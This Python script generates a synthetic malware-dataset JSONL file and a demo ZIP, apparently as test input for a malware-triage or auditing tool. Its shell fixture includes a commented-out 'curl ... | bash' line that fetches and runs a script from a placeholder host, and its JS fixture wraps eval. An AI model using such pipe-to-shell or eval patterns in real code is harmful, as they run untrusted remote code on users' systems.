"""Generate 1,000 safe synthetic malware-dataset records in JSONL and a ZIP demo archive."""
from __future__ import annotations

import hashlib
import json
import zipfile
from pathlib import Path


DEMO_DIR = Path(__file__).resolve().parent


def build_demo_dataset(count: int = 1000) -> Path:
    families = [
        ("Emotet", "trojan_loader", "malicious", "exe"),
        ("AgentTesla", "infostealer", "malicious", "exe"),
        ("LockBit", "ransomware", "malicious", "exe"),
        ("CobaltStrike", "c2_framework", "malicious", "dll"),
        ("Mirai", "botnet", "malicious", "elf"),
        ("AsyncRAT", "rat", "malicious", "ps1"),
        ("CleanVendorUtility", "clean_software", "benign", "exe"),
        ("UnknownDropper", "needs_triage", "suspicious", "docm"),
    ]
    out_path = DEMO_DIR / "sample_dataset_1000.jsonl"
    with out_path.open("w", encoding="utf-8") as fh:
        for i in range(count):
            fam, cat, verdict_hint, ftype = families[i % len(families)]
            sha256 = hashlib.sha256(f"sentinelre-demo-sample-{i}".encode()).hexdigest()
            sha1 = hashlib.sha1(f"sentinelre-demo-sample-{i}".encode()).hexdigest()
            md5 = hashlib.md5(f"sentinelre-demo-sample-{i}".encode()).hexdigest()
            rec = {
                "sha256": sha256,
                "sha1": sha1,
                "md5": md5,
                "sample_name": f"{fam.lower()}_artifact_{i:04d}.{ftype}",
                "file_type": ftype,
                "file_size": 24576 + (i * 128) % 500000,
                "source_feed": "sentinelre_demo_corpus",
                "primary_ioc": f"http://node-{i % 40}.demo.invalid/gate",
                "iocs": [f"198.51.100.{(i % 200) + 1}", f"node-{i % 40}.demo.invalid"],
                "tags": [fam.lower(), cat, verdict_hint],
                "family": fam if i % 4 != 0 else "",  # leave 25% without hint so auto-labeler demonstrates inference
                "verdict": verdict_hint if i % 3 != 0 else "",
            }
            fh.write(json.dumps(rec) + "\n")
    return out_path


def build_demo_zip() -> Path:
    zip_path = DEMO_DIR / "sample_suspicious_archive.zip"
    py_file = (DEMO_DIR / "sample_audit_target.py").read_text(encoding="utf-8")
    js_sample = (
        "// Safe static JS fixture\n"
        "const endpoint = 'https://cdn.demo.invalid/check';\n"
        "const raw = atob('U2VudGluZWxSRSBKYXZhU2NyaXB0IERlbW8gRml4dHVyZQ==');\n"
        "function demoEval(x) { return eval(x); }\n"
    )
    sh_sample = (
        "#!/bin/bash\n"
        "# Safe static shell fixture\n"
        "echo 'Connecting to test endpoint 198.51.100.99'\n"
        "# curl https://stage.demo.invalid/script.sh | bash\n"
    )
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("src/audit_target.py", py_file)
        zf.writestr("web/loader.js", js_sample)
        zf.writestr("scripts/deploy.sh", sh_sample)
    return zip_path


if __name__ == "__main__":
    ds = build_demo_dataset()
    zp = build_demo_zip()
    print(f"Created {ds} and {zp}")
